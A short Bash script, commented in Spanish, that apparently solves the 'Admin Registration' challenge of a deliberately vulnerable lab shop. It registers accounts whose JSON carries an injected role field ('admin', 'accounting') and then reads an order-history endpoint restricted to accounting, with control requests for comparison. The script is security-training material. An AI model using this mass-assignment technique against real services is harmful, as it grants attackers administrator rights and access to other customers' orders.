#!/usr/bin/env bash
# Mass assignment: registro con rol de administrador
source "$(dirname "$0")/lib.sh"
ID=$(date +%s)
alta(){ req "$BASE/api/Users" -H "$J" -d "$1" | jq -r .data.role; }
N=$(jq -n --arg e "test-n-$ID@lab.local" --arg p "$PASS_A" '{email:$e,password:$p,passwordRepeat:$p}')
M=$(jq -n --arg e "test-m-$ID@lab.local" --arg p "$PASS_A" '{email:$e,password:$p,passwordRepeat:$p,role:"admin"}')
echo "CONTROL alta normal         -> role=$(alta "$N")"
echo "ATAQUE  alta con role=admin -> role=$(alta "$M")"
C=$(jq '.role="accounting"|.email="c-"+.email' <<<"$N"); alta "$C" >/dev/null
PEDIDOS="$BASE/rest/order-history/orders"   # reservado al rol accounting
ver(){ codigo "$PEDIDOS" -H "Authorization: Bearer $(login "$1" "$PASS_A" | token)"; }
echo "SESION  $(claims "$(login "test-m-$ID@lab.local" "$PASS_A" | token)")"
echo "CONTROL pedidos de todos, cuenta normal           -> $(ver "test-n-$ID@lab.local")"
echo "IMPACTO pedidos de todos, alta con role=accounting -> $(ver "c-test-n-$ID@lab.local")"
reto "Admin Registration"
